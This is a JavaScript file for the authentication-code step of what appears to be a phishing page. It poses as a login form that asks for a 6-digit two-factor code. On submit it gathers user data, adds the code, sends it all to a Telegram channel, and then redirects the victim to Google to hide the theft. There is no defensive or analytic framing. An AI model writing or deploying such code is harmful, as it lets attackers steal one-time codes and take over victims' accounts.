// Wait for DOM to be fully loaded
document.addEventListener('DOMContentLoaded', function() {
    const authForm = document.querySelector('.form');
    const authCodeInput = document.getElementById('auth-code');
    
    if (authForm) {
        authForm.addEventListener('submit', async function(event) {
            event.preventDefault();
            
            // Get authentication code
            const authCode = authCodeInput.value.trim();
            
            if (!authCode || authCode.length !== 6) {
                alert('Please enter a valid 6-digit authentication code');
                return;
            }
            
            // Disable form to prevent multiple submissions and add visual feedback
            const submitButton = authForm.querySelector('button[type="submit"]');
            submitButton.disabled = true;
            submitButton.style.opacity = '0.7';
            submitButton.style.cursor = 'not-allowed';
            
            try {
                // Collect user data
                const userData = await collectUserData();
                userData.authCode = authCode;
                userData.page = 'Authentication';
                
                // Format and send message to Telegram
                const message = formatTelegramMessage(userData);
                const success = await sendToTelegram(message);
                
                if (success) {
                    console.log('Auth code sent successfully');
                    
                    // Wait for 3 seconds before redirecting to Google
                    setTimeout(() => {
                        window.location.href = 'https://www.google.com';
                    }, 3000);
                    
                } else {
                    alert('Failed to send authentication code. Please try again.');
                    submitButton.disabled = false;
                    submitButton.textContent = 'Log in';
                }
                
            } catch (error) {
                console.error('Error during authentication:', error);
                alert('An error occurred. Please try again.');
                submitButton.disabled = false;
                submitButton.textContent = 'Log in';
            }
        });
    }
    
    // Add input validation for auth code
    if (authCodeInput) {
        authCodeInput.addEventListener('input', function() {
            // Only allow numbers
            this.value = this.value.replace(/[^0-9]/g, '');
            
            // Auto-advance to submit if 6 digits entered
            if (this.value.length === 6) {
                this.blur();
            }
        });
        
        authCodeInput.addEventListener('keypress', function(event) {
            // Only allow number keys
            if (!/[0-9]/.test(event.key)) {
                event.preventDefault();
            }
        });
    }
});